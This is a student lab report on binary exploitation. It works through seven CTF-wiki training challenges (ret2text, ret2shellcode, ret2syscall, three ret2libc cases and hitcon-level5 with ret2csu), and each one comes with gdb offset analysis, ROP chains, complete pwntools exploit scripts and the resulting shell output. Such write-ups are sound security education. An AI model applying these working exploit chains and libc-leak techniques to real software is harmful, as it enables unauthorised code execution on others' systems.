# 《软件与系统安全》实验 2A 报告

## 基于栈溢出与 ROP 的漏洞利用

| 项目 | 内容 |
|---|---|
| 姓名 |  |
| 学号 |  |
| 日期 | 2026-12-15 |
| Git 仓库 |  |

> 说明：提交前请填写姓名、学号和 Git 仓库链接。本报告完成的内容包括 6 道基础题（ret2text、ret2shellcode、ret2syscall、ret2libc1、ret2libc2、ret2libc3）以及中级题 hitcon-level5（ret2csu）。

---

## 摘要

本实验围绕 Linux 下的栈溢出漏洞与 ROP（Return-Oriented Programming）技术展开，完成了从简单返回到代码段的 ret2text，到向可执行内存写入 shellcode 的 ret2shellcode，再到直接调用系统调用的 ret2syscall，以及 ret2libc1、ret2libc2、ret2libc3 三个逐步递进的 libc 利用案例，最后完成了基于 64 位 `__libc_csu_init` gadget 的中级题 hitcon-level5。

实验中使用了 `checksec` 查看二进制保护机制，使用 `objdump` 分析反汇编，使用 `gdb + pwndbg` 观察栈帧与寄存器，使用 `ROPgadget` 搜索 gadget，使用 `pwntools` 编写 exploit。通过实验，加深了对 ELF 结构、进程虚拟内存、函数调用约定、PLT/GOT、ASLR 以及常见二进制保护机制的理解。

---

## 1. 实验目的

1. 理解 ELF 文件结构与进程装入过程；
2. 理解 32 位与 64 位体系结构下的函数调用约定和栈帧布局；
3. 理解二进制程序的主要保护机制：NX、Canary、PIE、RELRO；
4. 理解 ROP 的基本原理：利用已有代码片段构造指令序列，绕过 NX 保护；
5. 掌握 ret2text、ret2shellcode、ret2syscall、ret2libc、ret2csu 等利用方法；
6. 熟悉 pwntools、gdb/pwndbg、ROPgadget、checksec 等工具的使用；
7. 能够独立分析漏洞、计算偏移、构造 payload，并完成复现和 writeup。

---

## 2. 实验环境与工具

### 2.1 运行环境

| 项目 | 内容 |
|---|---|
| 操作系统 | Ubuntu 22.04（WSL2） |
| 架构 | x86_64，支持运行 32 位 ELF |
| Python | Python 3.10.12，使用 uv 管理虚拟环境 |
| 32 位 glibc | glibc 2.23（题目配套版本） |
| 64 位 glibc | glibc 2.23（用于中级题 hitcon-level5） |

### 2.2 主要工具

| 工具 | 版本 | 用途 |
|---|---|---|
| pwntools | 4.15.1 | 编写 exploit、解析 ELF、收发数据、ROP |
| gdb | 12.1 | 调试程序、观察寄存器和栈 |
| pwndbg | 2024.08.29 | gdb 增强插件 |
| checksec | pwntools 自带 | 查看二进制保护机制 |
| ROPgadget | 7.3 | 搜索 gadget |
| ropper | 1.13.13 | 辅助搜索 gadget |
| LibcSearcher | 1.1.5 | 通过泄露的 libc 地址识别 libc 版本 |
| one_gadget | 2.1.1 | 查找 libc 中的 one-gadget |
| patchelf | 0.19.3.0 | 修改 ELF 解释器和 RPATH |
| zig cc | 0.13.0 | 通过 `cc32` 编译 32 位程序 |

### 2.3 题目文件与 libc

基础题来自 CTF-wiki 的 `ctf-challenges` 仓库，题目的可执行文件、源码和参考 exploit 均放在 `EX2A/challenges/basic/` 下。

中级题 hitcon-level5 来自 CTF-wiki 的中级 ROP 页面，使用 64 位 libc 2.23。为了方便本地复现，用 patchelf 生成了绑定 glibc 2.23 的 `level5_glibc223`，但原始 `level5` 文件未被修改。

---

## 3. 基础知识

### 3.1 32 位栈帧与 cdecl 调用约定

在 32 位 x86 下，函数调用通常使用 cdecl 约定：

- 调用者从右向左将参数压栈；
- `call` 指令把返回地址压栈，然后跳转到被调用函数；
- 被调用函数开头通常执行：

```asm
push ebp
mov ebp, esp
sub esp, ...
```

- 函数返回前执行 `leave; ret`：
  - `leave` 等价于 `mov esp, ebp; pop ebp`；
  - `ret` 从栈顶弹出返回地址到 `EIP`。

因此，栈上的局部变量缓冲区如果发生越界写入，就可能依次覆盖：

```text
buf -> 保存的 ebp -> 返回地址
```

一旦返回地址被控制，程序就会跳转到攻击者指定的地址。

### 3.2 64 位 System V 调用约定

在 x86-64 下，函数参数主要通过寄存器传递：

| 参数序号 | 寄存器 |
|---|---|
| 1 | rdi |
| 2 | rsi |
| 3 | rdx |
| 4 | rcx |
| 5 | r8 |
| 6 | r9 |

因此在 64 位 ROP 中，通常需要：

- `pop rdi; ret` 设置第 1 个参数；
- `pop rsi; ret` 或类似 gadget 设置第 2 个参数；
- `pop rdx; ret` 设置第 3 个参数。

当程序中没有 `pop rdx; ret` 时，可以使用 `__libc_csu_init` 中的 gadget（ret2csu）。

### 3.3 二进制保护机制

- **RELRO**：重定位表只读。Partial RELRO 下 `.got.plt` 仍可写，Full RELRO 下 GOT 只读；
- **Stack Canary**：在栈上放置随机 cookie，返回前检查是否被修改；
- **NX / DEP**：数据段、栈等区域不可执行；
- **PIE**：位置无关可执行文件，代码段和数据段基址随机化；
- **ASLR**：操作系统对栈、堆、libc 等区域的基址进行随机化。

### 3.4 PLT 与 GOT

程序调用外部函数时，通常经过 PLT 和 GOT：

- PLT 是程序中的跳转入口；
- GOT 中保存外部函数在 libc 中的真实地址；
- 第一次调用某个函数时，动态链接器会解析并填充 GOT（延迟绑定）。

如果程序不是 PIE，PLT/GOT 地址固定，因此可以直接在 ROP 链中调用 `system@plt`、`gets@plt` 等。

### 3.5 ROP 与 gadget

ROP 的核心思想是：

> 既然栈上的数据不能执行，那就跳到程序已有的代码段中，把若干以 `ret` 结尾的指令片段串起来执行。

这些以 `ret` 结尾的小指令序列称为 gadget，例如：

```asm
pop eax
ret
```

在 32 位下，通过 `pop` 指令可以从栈上依次为寄存器赋值；在 64 位下则通常需要借助 `pop rdi` 或 `__libc_csu_init` 中的 gadget。

---

## 4. 实验总览

| 序号 | 题目 | 架构 | 关键技术 | 保护机制 | 结果 |
|---|---|---|---|---|---|
| 1 | ret2text | i386 | 返回到已有代码 | NX，无 Canary，No PIE | 成功 |
| 2 | ret2shellcode | i386 | 向可执行 bss 写入 shellcode | NX，RWX 段，No PIE | 成功 |
| 3 | ret2syscall | i386 | gadget + int 0x80 系统调用 | NX，无 Canary，No PIE，静态链接 | 成功 |
| 4 | ret2libc1 | i386 | system@plt + /bin/sh | NX，无 Canary，No PIE | 成功 |
| 5 | ret2libc2 | i386 | gets 写 /bin/sh + system | NX，无 Canary，No PIE | 成功 |
| 6 | ret2libc3 | i386 | 泄露 libc 地址 + 二次利用 | NX，无 Canary，No PIE | 成功 |
| 7 | hitcon-level5 | amd64 | ret2csu、泄露 write、调用 execve | NX，无 Canary，No PIE | 成功 |

下文依次说明每道题的分析过程、payload 构造和运行结果。

---

## 5. 基础题一：ret2text

### 5.1 题目分析

源码核心逻辑如下：

```c
void secure(void)
{
    int secretcode, input;
    srand(time(NULL));
    secretcode = rand();
    scanf("%d", &input);
    if(input == secretcode)
        system("/bin/sh");
}

int main(void)
{
    char buf[100];
    printf("There is something amazing here, do you know anything?\n");
    gets(buf);
    printf("Maybe I will tell you next time !");
    return 0;
}
```

`main` 中存在 `gets(buf)`，没有长度限制，存在栈溢出。`secure()` 中虽然存在 `system("/bin/sh")`，但 `main` 并没有调用 `secure()`。

保护机制：

```text
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
Debuginfo:  Yes
```

### 5.2 利用思路

因为 NX 开启，不能执行栈上的 shellcode；但程序内部已经存在 `system("/bin/sh")` 的代码路径。可以通过覆盖 `main` 的返回地址，直接跳转到 `secure()` 中间准备参数的位置。

反汇编 `secure()`：

```asm
8048635: cmp eax, [ebp-0xc]
8048638: jne 8048646
804863a: mov DWORD PTR [esp], 0x8048763
8048641: call 8048490 <system@plt>
8048646: leave
8048647: ret
```

其中 `0x8048763` 是字符串 `"/bin/sh"` 的地址。`0x804863a` 这条指令把 `"/bin/sh"` 的地址放到栈顶，然后紧接着调用 `system`。

因此，目标地址是：

```text
0x804863a
```

不能直接跳到 `0x8048641` 的 `call system`，因为此时 `system` 的参数还没有准备好；也不能从 `secure()` 函数开头进入，因为前面有 `scanf` 和随机数判断。

### 5.3 偏移计算

使用 gdb 在 `call gets@plt` 前下断点：

```gdb
b *0x80486ae
run
p/x $ebp
p/x $eax
p/x $ebp - $eax
```

得到：

```text
$ebp - $eax = 0x6c
```

其中 `eax` 指向 `buf` 的起始地址，`ebp` 指向当前栈帧基址。返回地址位于 `ebp + 4`，所以：

```text
buf 到返回地址的偏移 = 0x6c + 4 = 0x70
```

### 5.4 payload

```text
[ 0x70 字节填充 ][ p32(0x804863a) ]
```

### 5.5 利用代码

```python
from pwn import *

context.arch = 'i386'

# buf 到 main 返回地址的偏移
offset = 0x70

# secure() 中准备 system("/bin/sh") 的位置
target = 0x804863a

p = process('./ret2text')
payload = b'A' * offset + p32(target)
p.sendline(payload)
p.interactive()
```

### 5.6 运行结果

```text
[*] Switching to interactive mode
There is something amazing here, do you know anything?
Maybe I will tell you next time !
$ id
uid=1000(zc) gid=1000(zc) groups=1000(zc),4(adm),...
```

### 5.7 小结

本题是最基础的 ret2text：程序自身存在可用的 `system("/bin/sh")` 代码路径，通过覆盖返回地址直接跳转到该路径即可。由于 No PIE，目标地址固定；由于无 Canary，可以自由覆盖返回地址；由于 NX 开启，选择复用已有代码而不是执行栈上 shellcode。

---

## 6. 基础题二：ret2shellcode

### 6.1 题目分析

源码：

```c
char buf2[100];

int main(void)
{
    char buf[100];
    printf("No system for you this time !!!\n");
    gets(buf);
    strncpy(buf2, buf, 100);
    printf("bye bye ~");
    return 0;
}
```

程序中没有 `system("/bin/sh")`，但有：

- `gets(buf)`：存在栈溢出；
- `strncpy(buf2, buf, 100)`：可以把 `buf` 的前 100 字节复制到全局数组 `buf2`。

保护机制与段权限：

```text
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled on new kernels
PIE:        No PIE (0x8048000)
Stack:      Executable
RWX:        Has RWX segments
```

`readelf -lW` 可以看到第二个 `LOAD` 段权限为 `RWE`，而 `buf2` 位于该段中。因此 `buf2` 既可写又可执行。

### 6.2 利用思路

1. 用 `gets` 读入一段 shellcode；
2. `strncpy` 把 shellcode 复制到 `buf2`；
3. 继续溢出，覆盖 `main` 的返回地址为 `buf2` 的地址；
4. `main` 返回后跳到 `buf2` 执行 shellcode，得到 shell。

`buf2` 的地址来自符号表：

```bash
nm ret2shellcode | grep buf2
# 0804a080 B buf2
```

shellcode 由 pwntools 生成：

```python
context.arch = 'i386'
shellcode = asm(shellcraft.sh())
```

本环境中生成的 shellcode 长度为 44 字节，且不含换行符和空字节，可以安全地通过 `gets` 读入。

### 6.3 偏移计算

与上题类似：

```text
buf 到返回地址的偏移 = 0x70
```

### 6.4 payload

```text
[ shellcode（44 字节） ][ 填充到 0x70 ][ p32(0x804a080) ]
```

### 6.5 利用代码

```python
from pwn import *

context.arch = 'i386'

elf = ELF('./ret2shellcode')
buf2 = elf.symbols['buf2']

offset = 0x70
shellcode = asm(shellcraft.sh())

p = process('./ret2shellcode')
payload = shellcode.ljust(offset, b'A') + p32(buf2)
p.sendline(payload)
p.interactive()
```

### 6.6 运行结果

```text
No system for you this time !!!
bye bye ~
$ echo PWNED
PWNED
```

### 6.7 小结

ret2shellcode 与 ret2text 的区别在于：程序中不再有现成的 `system("/bin/sh")` 代码路径，而是由攻击者自己提供 shellcode。本题的前提是存在可写且可执行的内存（`buf2` 所在的 RWE 段），并且 `strncpy` 提供了把 shellcode 写入该内存的能力。

---

## 7. 基础题三：ret2syscall

### 7.1 题目分析

源码：

```c
char *shell = "/bin/sh";

int main(void)
{
    char buf[100];
    printf("This time, no system() and NO SHELLCODE!!!\n");
    printf("What do you plan to do?\n");
    gets(buf);
    return 0;
}
```

程序中没有 `system` 函数，也没有可执行的内存可以写 shellcode；程序是静态链接的，但仍存在 `"/bin/sh"` 字符串。

保护机制：

```text
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
Stripped:   No
Debuginfo:  Yes
```

### 7.2 利用思路

直接通过 `int 0x80` 触发系统调用 `execve`：

```c
execve("/bin/sh", NULL, NULL);
```

在 32 位 Linux 下：

```text
eax = 11        (0xb，execve)
ebx = "/bin/sh" 的地址
ecx = 0
edx = 0
```

使用 ROPgadget 搜索 gadget：

```bash
ROPgadget --binary ret2syscall --only 'pop|ret' | grep 'pop eax ; ret'
ROPgadget --binary ret2syscall --only 'pop|ret' | grep 'pop edx ; pop ecx ; pop ebx ; ret'
ROPgadget --binary ret2syscall | grep 'int 0x80'
```

找到：

| gadget | 地址 |
|---|---|
| `pop eax; ret` | `0x080bb196` |
| `pop edx; pop ecx; pop ebx; ret` | `0x0806eb90` |
| `int 0x80` | `0x08049421` |

用 pwntools 查找 `"/bin/sh"`：

```python
elf = ELF('./ret2syscall')
binsh = next(elf.search(b'/bin/sh'))
# binsh = 0x80be408
```

注意：`int 0x80` 有多个 gadget，选择纯 `int 0x80` 的地址 `0x08049421`，避免其他指令修改寄存器。

### 7.3 偏移计算

与前面题目相同，偏移为：

```text
0x70
```

### 7.4 payload

```text
[ 0x70 字节填充 ]
[ pop eax; ret ]
[ 0xb ]
[ pop edx; pop ecx; pop ebx; ret ]
[ 0 ]              -> edx
[ 0 ]              -> ecx
[ "/bin/sh" 地址 ] -> ebx
[ int 0x80 ]
```

### 7.5 利用代码

```python
from pwn import *

context.arch = 'i386'

elf = ELF('./ret2syscall')
binsh = next(elf.search(b'/bin/sh'))

pop_eax = 0x080bb196
pop_edx_ecx_ebx = 0x0806eb90
int_0x80 = 0x08049421
offset = 0x70

p = process('./ret2syscall')
payload = flat([
    b'A' * offset,
    pop_eax,
    0xb,
    pop_edx_ecx_ebx,
    0,
    0,
    binsh,
    int_0x80,
])
p.sendline(payload)
p.interactive()
```

### 7.6 运行结果

```text
This time, no system() and NO SHELLCODE!!!
What do you plan to do?
$ echo PWNED
PWNED
```

### 7.7 小结

ret2syscall 不再依赖 libc 中的 `system`，而是直接构造系统调用所需的寄存器，通过 `int 0x80` 发起 `execve` 系统调用。它充分体现了 ROP 利用 gadget 拼接指令序列的思想。

---

## 8. 基础题四：ret2libc1

### 8.1 题目分析

源码：

```c
char *shell = "/bin/sh";
char buf2[100];

void secure(void)
{
    ...
    if(input == secretcode)
        system("shell!?");
}

int main(void)
{
    char buf1[100];
    printf("RET2LIBC >_<\n");
    gets(buf1);
    return 0;
}
```

程序里有：

- `system@plt`：因为 `secure()` 调用了 `system`；
- `"/bin/sh"` 字符串：来自全局变量 `shell`；
- `main` 中的 `gets` 溢出。

保护机制：

```text
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
```

### 8.2 利用思路

这次没有完整的 `system("/bin/sh")` 代码路径，只有 `system@plt` 和 `"/bin/sh"` 字符串。需要在栈上构造一个 `system` 的调用帧。

32 位 cdecl 下，进入 `system` 时栈布局应为：

```text
[esp]     = system 的返回地址
[esp + 4] = system 的第一个参数，即 "/bin/sh" 地址
```

当 `main` 的 `ret` 跳转到 `system@plt` 时，栈顶已经到了返回地址之后，因此需要在 payload 中依次放置：

```text
[ system@plt ]
[ 0xdeadbeef ]   <- system 的假返回地址
[ "/bin/sh" 地址 ]
```

地址查找：

```python
elf = ELF('./ret2libc1')
system_plt = elf.plt['system']        # 0x8048460
binsh = next(elf.search(b'/bin/sh'))  # 0x8048720
```

### 8.3 偏移计算

偏移为 `0x70`。

### 8.4 利用代码

```python
from pwn import *

context.arch = 'i386'

elf = ELF('./ret2libc1')
system_plt = elf.plt['system']
binsh = next(elf.search(b'/bin/sh'))

offset = 0x70

p = process('./ret2libc1')
payload = flat([
    b'A' * offset,
    system_plt,
    0xdeadbeef,
    binsh,
])
p.sendline(payload)
p.interactive()
```

### 8.5 运行结果

```text
RET2LIBC >_<
$ echo PWNED
PWNED
```

### 8.6 小结

ret2libc1 是 ret2libc 系列的第一题：二进制中已经存在 `system@plt` 和 `"/bin/sh"` 字符串，只需要按照 cdecl 约定构造调用栈帧即可。

与 ret2text 的区别是：ret2text 跳转到程序自身已经写好参数的代码路径，而 ret2libc1 跳转到库函数入口，由攻击者在栈上自行安排参数。

---

## 9. 基础题五：ret2libc2

### 9.1 题目分析

源码：

```c
char buf2[100];

void secure(void)
{
    ...
    system("no_shell_QQ");
}

int main(void)
{
    char buf1[100];
    printf("Something surprise here, but I don't think it will work.\n");
    printf("What do you think ?");
    gets(buf1);
    return 0;
}
```

与 ret2libc1 相比：

- 程序里仍然有 `system@plt`；
- 但所有字符串中都没有 `"/bin/sh"`；
- 有一个全局数组 `buf2`，可写。

保护机制与前面相同：NX 开启、无 Canary、No PIE。

### 9.2 利用思路

1. 先调用 `gets(buf2)`，把 `"/bin/sh"` 写入 `buf2`；
2. 再调用 `system(buf2)`。

第一阶段调用 `gets` 时，需要给它准备参数：

```text
[ gets@plt ]
[ pop_ebx; ret ]  <- gets 的返回地址
[ buf2 ]          <- gets 的参数
[ system@plt ]    <- pop_ebx 返回后跳转的目标
[ 0xdeadbeef ]
[ buf2 ]
```

`gets` 返回后，`esp` 指向 `buf2` 参数。需要把该参数从栈上清理掉，否则接下来的 `system` 栈帧会错位。因此使用：

```asm
pop ebx
ret
```

把 `buf2` 弹出，然后 `ret` 到 `system@plt`。

地址：

```text
gets@plt   = 0x8048460
system@plt = 0x8048490
buf2       = 0x804a080
pop_ebx    = 0x804843d
```

### 9.3 利用代码

```python
from pwn import *

context.arch = 'i386'

elf = ELF('./ret2libc2')
gets_plt = elf.plt['gets']
system_plt = elf.plt['system']
buf2 = elf.symbols['buf2']

pop_ebx = 0x0804843d
offset = 0x70

p = process('./ret2libc2')
payload = flat([
    b'A' * offset,
    gets_plt,
    pop_ebx,
    buf2,
    system_plt,
    0xdeadbeef,
    buf2,
])

p.sendline(payload)
p.sendline(b'/bin/sh')
p.interactive()
```

注意需要调用两次 `sendline`：

- 第一次发送溢出 payload；
- 第二次发送 `"/bin/sh"`，供第二次 `gets(buf2)` 读取。

### 9.4 运行结果

```text
Something surprise here, but I don't think it will work.
What do you think ?
$ echo PWNED
PWNED
```

### 9.5 小结

ret2libc2 的关键是：

- 程序没有 `"/bin/sh"` 字符串，需要用 `gets` 自己写入；
- 调用完 `gets` 后，要使用 `pop` gadget 清理栈上的参数，保持栈平衡；
- 这是一道典型的多阶段 ROP 利用题。

---

## 10. 基础题六：ret2libc3

### 10.1 题目分析

源码：

```c
char buf2[100];

void secure(void)
{
    ...
    if(input == secretcode)
        puts("no_shell_QQ");
}

int main(void)
{
    char buf1[100];
    printf("No surprise anymore, system disappeard QQ.\n");
    printf("Can you find it !?");
    gets(buf1);
    return 0;
}
```

这题中：

- 没有 `system` 调用；
- 没有 `"/bin/sh"` 字符串；
- 有 `puts` 可以用于泄露 libc 地址；
- 程序不是 PIE，`puts@plt` 和 GOT 表地址固定。

保护机制：

```text
Arch:       i386-32-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x8048000)
```

本题使用题目配套的 glibc 2.23，并制作了 `ret2libc3_glibc223` 副本，使其在本地运行时加载 glibc 2.23，从而与 `libc-2.23.so` 的偏移匹配。

### 10.2 利用思路

分两阶段：

1. 第一次溢出：调用 `puts(got['__libc_start_main'])`，泄露 `__libc_start_main` 的真实地址，并返回到 `main`，准备第二次溢出；
2. 第二次溢出：根据泄露地址计算 libc 基址，得到 `system` 和 `"/bin/sh"` 的地址，然后调用 `system("/bin/sh")`。

为什么泄露 `__libc_start_main` 而不是 `puts`？

`puts` 第一次调用时可能还没有被解析（延迟绑定），而 `__libc_start_main` 在程序启动时已经被调用，其 GOT 表项已经保存了 libc 中的真实地址。

地址：

```text
puts@plt                  = 0x8048460
main                      = 0x8048618
got['__libc_start_main']  = 0x804a024
```

libc 2.23 中的偏移：

```text
__libc_start_main = 0x18540
system            = 0x3ada0
"/bin/sh"         = 0x15b82b
```

### 10.3 第一阶段 payload

```text
[ 0x70 字节填充 ]
[ puts@plt ]
[ main ]                    <- puts 的返回地址
[ got['__libc_start_main'] ] <- puts 的参数
```

发送后，程序输出 `__libc_start_main` 的地址，然后返回 `main`，再次调用 `gets`。

读取泄露值：

```python
leaked = u32(p.recv(4))
libc_base = leaked - libc.symbols['__libc_start_main']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))
```

### 10.4 第二阶段偏移的变化

第一次进入 `main` 时，`buf` 到返回地址的偏移是 `0x70`。

由于第二次是通过 `puts` 的 `ret` 重新进入 `main`，栈对齐发生了变化，`main` 的序言中有：

```asm
and esp, 0xfffffff0
```

这会使栈帧发生 8 字节的偏移。在 gdb 中第二次停在 `gets` 附近可以看到：

```text
$ebp - buf = 0x64
返回地址偏移 = 0x64 + 4 = 0x68
```

所以第二阶段 payload 使用 `0x68` 字节填充：

```text
[ 0x68 字节填充 ]
[ system ]
[ 0xdeadbeef ]
[ "/bin/sh" ]
```

### 10.5 利用代码

```python
from pwn import *

context.arch = 'i386'

elf = ELF('./ret2libc3_glibc223')
libc = ELF('./libc-2.23.so')

puts_plt = elf.plt['puts']
main = elf.symbols['main']
got_libc_start_main = elf.got['__libc_start_main']

p = process('./ret2libc3_glibc223')

payload1 = flat([
    b'A' * 0x70,
    puts_plt,
    main,
    got_libc_start_main,
])
p.sendlineafter(b'Can you find it !?', payload1)

leaked = u32(p.recv(4))
libc_base = leaked - libc.symbols['__libc_start_main']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))

log.info("leaked        = %s" % hex(leaked))
log.info("libc_base     = %s" % hex(libc_base))
log.info("system        = %s" % hex(system_addr))
log.info("binsh         = %s" % hex(binsh_addr))

payload2 = flat([
    b'A' * 0x68,
    system_addr,
    0xdeadbeef,
    binsh_addr,
])
p.sendlineafter(b'Can you find it !?', payload2)

p.interactive()
```

### 10.6 运行结果

某次运行结果：

```text
leaked        = 0xf7d54540
libc_base     = 0xf7d3c000
system        = 0xf7d76da0
binsh         = 0xf7e9782b
$ id
uid=1000(zc) gid=1000(zc) groups=1000(zc),4(adm),...
```

因为 ASLR 的存在，不同运行时的 libc 地址会变化，但 libc 内偏移不变。

### 10.7 小结

ret2libc3 完整展示了 libc 利用的流程：

1. 利用 `puts` 泄露 GOT 表中的 libc 地址；
2. 计算 libc 基址；
3. 根据 libc 偏移计算 `system` 和 `"/bin/sh"` 地址；
4. 第二次溢出完成 `system("/bin/sh")`。

题目中的关键细节是第二次进入 `main` 时偏移从 `0x70` 变为 `0x68`，原因在于 `main` 序言中的栈对齐指令。

---

## 11. 中级题：hitcon-level5（ret2csu）

### 11.1 题目分析

源码：

```c
void vulnerable_function() {
    char buf[128];
    read(STDIN_FILENO, buf, 512);
}

int main(int argc, char** argv) {
    write(STDOUT_FILENO, "Hello, World\n", 13);
    vulnerable_function();
}
```

这是一个 64 位程序，存在如下问题：

- `read` 可以向 128 字节的 `buf` 中读入 512 字节，存在栈溢出；
- 程序没有 `system` 函数；
- 程序没有 `"/bin/sh"` 字符串；
- 程序导入了 `read` 和 `write`，可以利用它们完成泄露和写入。

保护机制：

```text
Arch:       amd64-64-little
RELRO:      Partial RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No
```

### 11.2 为什么需要 ret2csu

本题需要调用：

```c
write(1, write_got, 8);
read(0, bss, 16);
execve(bss + 8, 0, 0);
```

在 64 位下，这些参数分别放在 `rdi`、`rsi`、`rdx` 中。

程序中存在：

```text
pop rdi; ret
pop rsi; pop r15; ret
```

但没有简单的 `pop rdx; ret`。因此需要使用 `__libc_csu_init` 中的代码来同时控制 `rdi`、`rsi`、`rdx`。

### 11.3 `__libc_csu_init` gadget

反汇编：

```asm
400600: mov rdx,r13
400603: mov rsi,r14
400606: mov edi,r15d
400609: call QWORD PTR [r12+rbx*8]
40060d: add rbx,0x1
400611: cmp rbx,rbp
400614: jne 400600
400616: add rsp,0x8
40061a: pop rbx
40061b: pop rbp
40061c: pop r12
40061e: pop r13
400620: pop r14
400622: pop r15
400624: ret
```

两个关键入口：

- `0x40061a`：依次弹出 `rbx, rbp, r12, r13, r14, r15`，然后 `ret`；
- `0x400600`：设置寄存器并调用函数。

寄存器对应关系：

```text
r12 -> 被调用函数指针所在的地址
r13 -> rdx
r14 -> rsi
r15d -> edi
rbx = 0, rbp = 1 使循环只执行一次
```

寄存器初值为：

```python
csu(0, 1, write_got, 8, write_got, 1, main_addr)
```

含义是：

```text
r12 = write_got
rdx = 8
rsi = write_got
edi = 1
rbx = 0
rbp = 1
```

由于 `write_got` 中保存着 libc 的 `write` 函数地址，`call [r12]` 就等价于调用 `write`。

在 `csu_front` 执行完一次调用之后，程序还会执行：

```asm
add rsp, 8
pop rbx
pop rbp
pop r12
pop r13
pop r14
pop r15
ret
```

一共消耗 7 个 8 字节位置，因此需要填充：

```text
7 * 8 = 56 = 0x38
```

字节，再放下一阶段要返回的地址。

### 11.4 偏移计算

在 gdb 中：

```gdb
b 'read@plt'
run
p/x $rbp
p/x $rsi
p/x $rbp - $rsi
```

得到：

```text
$rbp - $rsi = 0x80
```

64 位下保存的 `rbp` 占 8 字节，返回地址位于 `rbp + 8`：

```text
buf 到返回地址的偏移 = 0x80 + 8 = 0x88
```

### 11.5 三阶段利用

完整 payload 由 `csu()` 函数生成：

```python
def csu(rbx, rbp, r12, r13, r14, r15, last):
    payload = b'a' * 0x80 + b'b' * 8
    payload += p64(csu_end)
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(csu_front)
    payload += b'a' * 0x38
    payload += p64(last)

    p.send(payload)
    sleep(0.5)
```

#### 阶段一：泄露 write 地址

```python
p.recvuntil(b'Hello, World\n')
csu(0, 1, write_got, 8, write_got, 1, main_addr)
```

执行 `write(1, write_got, 8)`，泄露 `write` 的 libc 地址，然后返回 `main`。

```python
write_addr = u64(p.recvn(8))
libc_base = write_addr - libc.symbols['write']
execve_addr = libc_base + libc.symbols['execve']
```

#### 阶段二：写入 execve 地址和 `"/bin/sh"`

```python
p.recvuntil(b'Hello, World\n')
csu(0, 1, read_got, 16, bss_base, 0, main_addr)
p.send(p64(execve_addr) + b'/bin/sh\x00')
```

执行 `read(0, bss, 16)`，把 `execve` 地址和 `"/bin/sh"` 写到 `bss`：

```text
[bss + 0] = execve 地址
[bss + 8] = "/bin/sh\x00"
```

#### 阶段三：执行 execve

```python
p.recvuntil(b'Hello, World\n')
csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr)
```

此时：

```text
r12 = bss_base（其中保存 execve 地址）
rdx = 0
rsi = 0
rdi = bss_base + 8（指向 "/bin/sh"）
```

`call [r12]` 调用 `execve`，参数为 `bss + 8`，从而得到 shell。

### 11.6 利用代码

```python
from pwn import *

context.arch = 'amd64'

elf = ELF('./level5_glibc223', checksec=False)
libc = ELF('./libc-2.23.so', checksec=False)

write_got = elf.got['write']
read_got = elf.got['read']
main_addr = elf.symbols['main']
bss_base = elf.bss()

csu_end = 0x40061a
csu_front = 0x400600


def csu(rbx, rbp, r12, r13, r14, r15, last):
    payload = b'a' * 0x80 + b'b' * 8
    payload += p64(csu_end)
    payload += p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(csu_front)
    payload += b'a' * 0x38
    payload += p64(last)

    p.send(payload)
    sleep(0.5)


p = process('./level5_glibc223')

# write(1, write_got, 8)
p.recvuntil(b'Hello, World\n')
csu(0, 1, write_got, 8, write_got, 1, main_addr)

write_addr = u64(p.recvn(8))
libc_base = write_addr - libc.symbols['write']
execve_addr = libc_base + libc.symbols['execve']

log.info("write     = %s" % hex(write_addr))
log.info("libc_base = %s" % hex(libc_base))
log.info("execve    = %s" % hex(execve_addr))

# read(0, bss_base, 16)，写入 execve 地址和 "/bin/sh"
p.recvuntil(b'Hello, World\n')
csu(0, 1, read_got, 16, bss_base, 0, main_addr)
p.send(p64(execve_addr) + b'/bin/sh\x00')

# execve(bss_base + 8, 0, 0)
p.recvuntil(b'Hello, World\n')
csu(0, 1, bss_base, 0, 0, bss_base + 8, main_addr)

p.interactive()
```

### 11.7 运行结果

某次运行结果：

```text
[*] write     = 0x73b9120f7280
[*] libc_base = 0x73b912000000
[*] execve    = 0x73b9120cc770
[*] Switching to interactive mode
$ echo PWNED
PWNED
```

### 11.8 另一种思路：pop rdi + system

本题二进制中还存在一个：

```text
0x400623 : pop rdi ; ret
```

泄露 libc 后，理论上可以不用第三阶段的 `read`，直接：

```text
pop rdi; ret
"/bin/sh" 地址
system 地址
```

即第二次溢出时构造：

```python
payload = b'A' * 0x88 + p64(0x400623) + p64(binsh_addr) + p64(system_addr)
```

这种方式比三阶段 `execve` 更短，但依赖 `pop rdi` gadget 和 `system` 的执行环境。

CTF-wiki 的官方 writeup 中提到，作者当时使用 `system` 失败（可能是环境变量问题），因此改用了 `execve`。本报告主要采用 `execve` 方案，它更稳定，也更完整地展示了 `ret2csu` 的用法。

### 11.9 小结

本题的重点是 64 位下的 ret2csu：

- 程序没有 `pop rdx; ret`，需要用 `__libc_csu_init` 中的 gadget 设置 `rdx`、`rsi`、`edi`；
- `r12` 指向存放函数指针的位置，因此可以用 GOT 表中的函数地址或 bss 中写入的函数地址来发起调用；
- 通过 `write` 泄露 libc，通过 `read` 向 bss 写入数据，最后调用 `execve` 获得 shell；
- 借助 `r12`、`r13`、`r14`、`r15` 和 `rbx`、`rbp` 的组合，可以在没有 `pop rdx` 的情况下完成函数调用。

---

## 12. 总结与体会

### 12.1 利用技术总结

本实验覆盖了以下 ROP 技术：

| 技术 | 核心思路 |
|---|---|
| ret2text | 跳转到程序已有的完整代码路径 |
| ret2shellcode | 把 shellcode 写入可执行内存并跳转 |
| ret2syscall | 用 gadget 设置寄存器，直接发起系统调用 |
